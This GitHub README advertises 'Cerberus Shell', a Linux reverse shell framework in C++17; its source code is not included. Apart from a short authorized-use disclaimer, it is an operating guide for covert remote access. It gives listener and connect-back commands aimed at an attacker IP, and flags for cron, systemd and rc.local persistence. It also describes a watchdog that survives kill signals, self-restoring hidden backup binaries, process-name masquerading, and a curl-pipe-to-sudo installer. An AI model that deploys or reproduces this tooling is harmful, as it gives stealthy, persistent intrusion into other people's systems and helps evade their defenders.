<div align="center">

<img src="https://img.shields.io/badge/%F0%9F%90%BA-CERBERUS%20SHELL-red?style=for-the-badge&labelColor=000000&color=CC0000" alt="Cerberus Shell" height="45"/>

# CERBERUS SHELL

### 🔥 Ultimate Shellcode For Linux — Built in C++17

<br/>

[![Version](https://img.shields.io/badge/version-1.0.0-blue?style=flat-square&logo=github)](https://github.com/CerberusMrXi/Cerberus-shellcode-linux)
[![C++17](https://img.shields.io/badge/C%2B%2B-17-00599C?style=flat-square&logo=cplusplus&logoColor=white)](https://github.com/CerberusMrXi/Cerberus-shellcode-linux)
[![Linux](https://img.shields.io/badge/Linux-Kali%20%7C%20Ubuntu%20%7C%20Debian-FCC624?style=flat-square&logo=linux&logoColor=black)](https://github.com/CerberusMrXi/Cerberus-shellcode-linux)
[![License](https://img.shields.io/badge/license-MIT-green?style=flat-square)](LICENSE)
[![Build](https://img.shields.io/badge/build-passing-brightgreen?style=flat-square&logo=github-actions&logoColor=white)](https://github.com/CerberusMrXi/Cerberus-shellcode-linux)
[![Platform](https://img.shields.io/badge/platform-x86__64-lightgrey?style=flat-square&logo=linux)](https://github.com/CerberusMrXi/Cerberus-shellcode-linux)
[![Stars](https://img.shields.io/github/stars/CerberusMrXi/Cerberus-shellcode-linux?style=flat-square&logo=github&color=yellow)](https://github.com/CerberusMrXi/Cerberus-shellcode-linux/stargazers)

<br/>

> **Named after the three-headed guardian of the underworld — Cerberus Shell delivers three layers of unstoppable reliability:**  
> **Auto-Reconnect · Heartbeat Keep-Alive · System Persistence**

<br/>

[🚀 Quick Start](#-quick-start) · [📦 Installation](#-installation) · [📖 Usage](#-usage-examples) · [🔧 Options](#-command-line-options) · [📊 Architecture](#-architecture) · [🐛 Troubleshooting](#-troubleshooting)

---

</div>

## ⚠️ Legal Disclaimer

> [!CAUTION]
> **This tool is strictly for EDUCATIONAL and AUTHORIZED SECURITY TESTING purposes only.**
>
> | ✅ Permitted | ❌ Prohibited |
> |---|---|
> | Authorized penetration testing | Unauthorized system access |
> | Security research in isolated labs | Deploying on production systems without permission |
> | CTF competitions and training | Any activity violating local or international law |
> | Controlled red team operations | Targeting individuals or organizations without consent |
>
> **The author (Sudeepa Wanigarathna) bears NO responsibility for misuse of this tool.**  
> You are solely responsible for ensuring your use complies with all applicable laws and regulations.

---

## 📖 Overview
<br>
<img width="1709" height="871" alt="c shell" src="https://github.com/user-attachments/assets/533d4735-77a7-49e8-8f21-092cfdecf90b" /><br><br>

**Cerberus Shell** is a professional-grade, ultra-stable reverse shell framework engineered for authorized security assessments and penetration testing workflows. Implemented in modern **C++17** with zero external dependencies, it delivers enterprise-level reliability out of the box.

```
  ╔═╗┌─┐┬─┐┌┐ ┌─┐┬─┐┬ ┬┌─┐  ╔═╗┬ ┬┌─┐┬  ┬
  ║  ├┤ ├┬┘├┴┐├┤ ├┬┘│ │└─┐  ╚═╗├─┤├┤ │  │
  ╚═╝└─┘┴└─└─┘└─┘┴└─└─┘└─┘  ╚═╝┴ ┴└─┘┴─┘┴─┘
       Three Heads. One Goal. Zero Downtime.
```

### Why Cerberus?

| Layer | Capability | Benefit |
|---|---|---|
| 🐺 **Head 1** | Auto-Reconnect with Exponential Backoff | Never loses the session |
| 🐺 **Head 2** | Heartbeat Keep-Alive System | Maintains connection health |
| 🐺 **Head 3** | Cron / SystemD / RC.Local Persistence | Survives reboots |

---

## ✨ Features

<table>
<tr>
<td width="50%">

### 🔌 Connectivity
- **🔄 Auto-Reconnect** — Infinite retry with exponential backoff
- **💓 Heartbeat** — Keep-alive packets prevent timeout
- **📊 Socket Polling** — Detects disconnection instantly
- **⚡ Fast Reconnect** — Back online in < 3 seconds

</td>
<td width="50%">

### 🛡️ Resilience
- **🔁 Watchdog Process** — Fork protection & auto-restart
- **📦 Self-Healing** — Recreates binary if deleted
- **🏗️ Persistence** — Cron, SystemD, RC.Local support
- **💻 Reboot Survival** — Comes back after system restart

</td>
</tr>
<tr>
<td width="50%">

### 👁️ Stealth
- **🔍 Process Renaming** — Blends with system processes
- **🚀 Background Daemon** — Silent background operation
- **📁 Backup Copies** — `/tmp`, `/var/tmp`, `/dev/shm`

</td>
<td width="50%">

### 🛠️ Engineering
- **🔧 Zero Dependencies** — Pure C++17, stdlib only
- **📝 Verbose Logging** — Full debug traceability
- **🧪 Dry-Run Mode** — Test safely before deploying
- **⚙️ Configurable** — Heartbeat, retry, daemon flags

</td>
</tr>
</table>

---

## 🛡️ Threat Resistance Matrix

| Threat Vector | Protection Mechanism | Status |
|---|---|---|
| 🔥 Process killed by user | Watchdog auto-restarts the child | ✅ Protected |
| 🗑️ Binary deleted from disk | Self-restores from `/tmp` backup | ✅ Protected |
| 💻 System reboot / power loss | Cron job / SystemD unit re-executes | ✅ Protected |
| 🌐 Network disconnection | Exponential backoff reconnect loop | ✅ Protected |
| 💀 SIGTERM / SIGKILL signals | Watchdog detects PID death & restarts | ✅ Protected |
| 📡 Remote shell closure | Instant disconnection detection & reconnect | ✅ Protected |
| 🔍 Process enumeration (ps/top) | Stealth process name masquerading | ✅ Protected |

---

## 🚀 Quick Start

**Step 1 — Start your listener on the attacker machine:**
```bash
nc -lvnp 4444
```

**Step 2 — Compile and run on the target:**
```bash
# Clone
git clone https://github.com/CerberusMrXi/Cerberus-shellcode-linux.git
cd Cerberus-shellcode-linux

# Compile
g++ -std=c++17 -O2 -pthread -fno-stack-protector -z execstack -o cerberus cerberus_shell.cpp

# Connect
./cerberus --ip <ATTACKER_IP> --port 4444 --no-auth
```

> 💡 **Pro Tip:** Always use `--dry-run --verbose` first to validate configuration before live execution.

---

## 📦 Installation

### Method 1 — Quick Install Script
```bash
curl -sSL https://raw.githubusercontent.com/CerberusMrXi/Cerberus-shellcode-linux/main/install.sh | sudo bash
```

### Method 2 — Manual Compilation
```bash
# Clone the repository
git clone https://github.com/CerberusMrXi/Cerberus-shellcode-linux.git
cd Cerberus-shellcode-linux

# Compile with C++17
g++ -std=c++17 -O2 -pthread -fno-stack-protector -z execstack -o cerberus cerberus_shell.cpp

# Install system-wide (optional)
sudo cp cerberus /usr/local/bin/
sudo chmod 755 /usr/local/bin/cerberus
```

### Method 3 — Makefile Build System
```bash
make              # Standard build
sudo make install # Install to /usr/local/bin
make test         # Run test suite
make clean        # Clean build artifacts
```

---

## 📖 Usage Examples

### Basic Connection
```bash
cerberus --ip 192.168.1.100 --port 4444
```

### Skip Auth Prompt (Testing Environments)
```bash
cerberus --ip 192.168.1.100 --port 4444 --no-auth
```

### Verbose Debug Output
```bash
cerberus --ip 192.168.1.100 --port 4444 --verbose --no-auth
```

### Dry Run — Validate Config Without Execution
```bash
cerberus --ip 192.168.1.100 --port 4444 --dry-run --verbose --no-auth
```

### Silent Background Daemon
```bash
cerberus --ip 192.168.1.100 --port 4444 --background --no-auth
```

### Tuned Heartbeat & Retry Intervals
```bash
cerberus --ip 192.168.1.100 --port 4444 --heartbeat 5 --retry 3 --no-auth
```

### Install System Persistence
```bash
sudo cerberus --ip 192.168.1.100 --port 4444 --install --no-auth
```

---

## 🔧 Command Line Options

| Flag | Description | Default |
|---|---|---|
| `--ip <IP>` | Attacker/listener IP address | `192.168.8.106` |
| `--port <PORT>` | Listener port number | `4444` |
| `--retry <N>` | Seconds between reconnect attempts | `5` |
| `--heartbeat <N>` | Heartbeat packet interval (seconds) | `10` |
| `--verbose` | Enable detailed diagnostic output | `off` |
| `--dry-run` | Simulate execution without connecting | `off` |
| `--no-auth` | Skip authorization confirmation prompt | `off` |
| `--background` | Fork to background daemon mode | `off` |
| `--install` | Install Cron + SystemD persistence | `off` |
| `--help` | Display help and exit | — |

---

## 📊 Architecture

```
┌──────────────────────────────────────────────────────────────┐
│                      CERBERUS SHELL v1.0.0                   │
│                  Three-Headed Security Engine                │
├──────────────────────────────────────────────────────────────┤
│                                                              │
│  ┌────────────────────────────────────────────────────────┐  │
│  │                  CONNECTION MANAGER                    │  │
│  │   Socket Creation → DNS Resolution → TCP Connect      │  │
│  │   Exponential Backoff → Timeout Handling → Retry      │  │
│  └────────────────────────┬───────────────────────────────┘  │
│                           │                                  │
│  ┌────────────────────────▼───────────────────────────────┐  │
│  │                  HEARTBEAT SYSTEM                      │  │
│  │   Keepalive Packets → Socket Poll → Loss Detection    │  │
│  │   Thread-Safe State → Reconnect Trigger               │  │
│  └────────────────────────┬───────────────────────────────┘  │
│                           │                                  │
│  ┌────────────────────────▼───────────────────────────────┐  │
│  │                 PERSISTENCE ENGINE                     │  │
│  │   Cron Jobs → SystemD Units → RC.Local Hooks          │  │
│  │   Backup Binary Copies → Self-Restore on Delete       │  │
│  └────────────────────────┬───────────────────────────────┘  │
│                           │                                  │
│  ┌────────────────────────▼───────────────────────────────┐  │
│  │                  WATCHDOG PROCESS                      │  │
│  │   fork() Protection → PID Monitoring → Auto-Restart   │  │
│  │   Signal Handling → Stealth Process Renaming          │  │
│  └────────────────────────────────────────────────────────┘  │
└──────────────────────────────────────────────────────────────┘
```

---

## 🛠️ Compilation Reference

| Build Type | Command |
|---|---|
| **Standard** | `g++ -std=c++17 -O2 -pthread -fno-stack-protector -z execstack -o cerberus cerberus_shell.cpp` |
| **Debug** | `g++ -std=c++17 -g -O0 -pthread -fno-stack-protector -z execstack -o cerberus-debug cerberus_shell.cpp` |
| **Release (Optimized)** | `g++ -std=c++17 -O3 -pthread -fno-stack-protector -z execstack -DNDEBUG -o cerberus cerberus_shell.cpp` |
| **Static Binary** | `g++ -std=c++17 -static -O2 -pthread -fno-stack-protector -z execstack -o cerberus-static cerberus_shell.cpp` |
| **32-bit** | `g++ -m32 -std=c++17 -O2 -pthread -fno-stack-protector -z execstack -o cerberus-32 cerberus_shell.cpp` |

---

## 🖥️ System Requirements

| Component | Requirement |
|---|---|
| **Operating System** | Linux — Kali, Ubuntu, Debian, RHEL, Fedora, Arch |
| **Compiler** | GCC / G++ 7.0 or newer |
| **C++ Standard** | C++17 (mandatory) |
| **Architecture** | x86_64 (32-bit via `-m32` flag) |
| **RAM** | 256 MB+ |
| **Disk** | 5 MB+ |
| **Privileges** | Root required for `--install` and persistence |

---

## 📁 Repository Structure

```
Cerberus-shellcode-linux/
├── 📄 README.md              — Project documentation (you are here)
├── 📄 LICENSE                — MIT License
├── 📄 .gitignore             — Git exclusion rules
├── 📄 Makefile               — Build automation
├── 📄 CMakeLists.txt         — CMake configuration
├── 📄 install.sh             — One-click installer script
├── 📄 cerberus_shell.cpp     — Core source code (600+ lines)
├── 📄 config.yaml            — Runtime configuration
├── 📁 docs/
│   ├── INSTALL.md            — Detailed installation guide
│   ├── USAGE.md              — Full usage reference
│   └── SECURITY.md           — Security policy & disclosure

```

---

## 🐛 Troubleshooting

<details>
<summary><strong>❌ Compilation Error: 'uint16_t' not declared</strong></summary>

```bash
# Ensure C++17 standard is explicitly set
g++ -std=c++17 -O2 -pthread -fno-stack-protector -z execstack -o cerberus cerberus_shell.cpp
```
</details>

<details>
<summary><strong>❌ Permission Denied on Execution</strong></summary>

```bash
chmod +x cerberus
sudo ./cerberus --ip <IP> --port 4444
```
</details>

<details>
<summary><strong>❌ Port Already in Use</strong></summary>

```bash
# Option A: Use a different port
./cerberus --ip <IP> --port 5555

# Option B: Kill the occupying process
sudo lsof -i :4444
sudo kill -9 <PID>
```
</details>

<details>
<summary><strong>❌ Connection Refused</strong></summary>

```bash
# Ensure listener is running BEFORE launching cerberus
nc -lvnp 4444

# Then in another terminal
./cerberus --ip <ATTACKER_IP> --port 4444
```
</details>

<details>
<summary><strong>❌ mmap / Memory Allocation Failed</strong></summary>

```bash
# Elevated privileges required for memory operations
sudo ./cerberus --ip <IP> --port 4444
```
</details>

---

## 🗑️ Uninstallation

```bash
# 1. Stop and disable systemd service
sudo systemctl stop cerberus 2>/dev/null
sudo systemctl disable cerberus 2>/dev/null
sudo rm -f /etc/systemd/system/cerberus.service
sudo systemctl daemon-reload

# 2. Remove system binary
sudo rm -f /usr/local/bin/cerberus

# 3. Remove configuration and logs
sudo rm -rf /etc/cerberus /var/log/cerberus

# 4. Remove cron persistence
crontab -l | grep -v cerberus | crontab -

# 5. Remove rc.local entry
sudo sed -i '/cerberus/d' /etc/rc.local 2>/dev/null

# 6. Remove source directory
rm -rf ~/Cerberus-shellcode-linux
```

---

## 📊 Project Statistics

<div align="center">

| Metric | Value |
|---|---|
| 📝 Lines of Code | 600+ |
| 📦 Source File Size | ~25 KB |
| ⚙️ Compiled Binary | ~200 KB |
| 🔗 External Dependencies | **0** (Pure C++) |
| ⏱️ Compilation Time | < 5 seconds |
| 💾 Runtime Memory | < 5 MB |
| ⚡ Connection Time | < 2 seconds |
| 📡 Reconnect Time | < 3 seconds |
| 💓 Heartbeat Overhead | < 1 KB/s |
| 🖥️ CPU Usage | < 1% |

</div>

---

## 💡 Pro Tips

| Scenario | Recommended Flags |
|---|---|
| **Maximum Stability** | `--heartbeat 5 --retry 3` |
| **Stealth Operation** | `--background --no-auth` |
| **Safe Testing** | `--dry-run --verbose --no-auth` |
| **Persistent Access** | `sudo --install --background --no-auth` |
| **Debug Session** | `--verbose --no-auth` |

---

## 🎯 Use Cases

| Scenario | Application |
|---|---|
| 🔴 **Penetration Testing** | Establishing stable C2 channels during engagements |
| 🏆 **CTF Competitions** | Reliable shell access for competition flags |
| 🔬 **Security Research** | Studying reverse shell behavior and evasion |
| ⚔️ **Red Teaming** | Long-duration persistent access mechanisms |
| 🎓 **Security Training** | Hands-on learning about shell frameworks |

---

## 📋 Quick Reference Card

```bash
# ── SETUP ──────────────────────────────────────────────────────
git clone https://github.com/CerberusMrXi/Cerberus-shellcode-linux.git
cd Cerberus-shellcode-linux
g++ -std=c++17 -O2 -pthread -fno-stack-protector -z execstack -o cerberus cerberus_shell.cpp

# ── LISTENER (attacker machine) ────────────────────────────────
nc -lvnp 4444

# ── RUN ────────────────────────────────────────────────────────
./cerberus --ip <IP> --port 4444 --no-auth          # Basic
./cerberus --ip <IP> --port 4444 --dry-run --verbose # Test
./cerberus --ip <IP> --port 4444 --background        # Daemon
sudo ./cerberus --ip <IP> --port 4444 --install      # Persist

# ── REMOVE ─────────────────────────────────────────────────────
sudo rm -f /usr/local/bin/cerberus
crontab -l | grep -v cerberus | crontab -
```

---

## 🤝 Contributing

Contributions from the security community are welcome!

1. **Fork** the repository
2. **Create** a feature branch: `git checkout -b feature/your-feature`
3. **Commit** your changes: `git commit -m 'feat: add your feature'`
4. **Push** to the branch: `git push origin feature/your-feature`
5. **Open** a Pull Request with a clear description

Please ensure all contributions comply with the [legal disclaimer](#️-legal-disclaimer) above.

---

## 📈 Changelog

### v1.0.0 — 2024 (Initial Release)
- ✅ Auto-reconnect with exponential backoff
- ✅ Heartbeat keep-alive system
- ✅ Cron / SystemD / RC.Local persistence
- ✅ Watchdog process with auto-restart
- ✅ Self-healing binary restore
- ✅ Background daemon mode
- ✅ Stealth process renaming
- ✅ Dry-run testing mode
- ✅ Verbose diagnostic logging

---

## 🔒 Security Notes

- All connections are **TCP-based** (no built-in encryption)
- For encrypted channels, **tunnel through SSH** or a VPN
- Persistence installation **requires root privileges**
- Backup binaries are stored in `/tmp`, `/var/tmp`, `/dev/shm`
- **Report vulnerabilities:** Open a [GitHub Security Advisory](https://github.com/CerberusMrXi/Cerberus-shellcode-linux/security/advisories)
- **Response time:** 48 hours · **Disclosure policy:** 90-day responsible disclosure

---

## 📝 License

This project is licensed under the **MIT License** — see the [LICENSE](LICENSE) file for full details.

---

<div align="center">

## 👤 Author

**Sudeepa Wanigarathna**

[![GitHub](https://img.shields.io/badge/GitHub-CerberusMrXi-181717?style=for-the-badge&logo=github)](https://github.com/CerberusMrXi)
[![Issues](https://img.shields.io/badge/Report-Issue-red?style=for-the-badge&logo=github)](https://github.com/CerberusMrXi/Cerberus-shellcode-linux/issues)
[![Stars](https://img.shields.io/github/stars/CerberusMrXi/Cerberus-shellcode-linux?style=for-the-badge&logo=github&color=yellow&label=Star%20this%20repo)](https://github.com/CerberusMrXi/Cerberus-shellcode-linux/stargazers)

<br/>

---

*Built with ❤️ for the security research community*

**"Three-Headed Security: Protection · Detection · Execution"**

**Cerberus Shell v1.0.0 · Copyright © 2024 Sudeepa Wanigarathna · MIT License**

[⬆ Back to Top](#cerberus-shell)

</div>
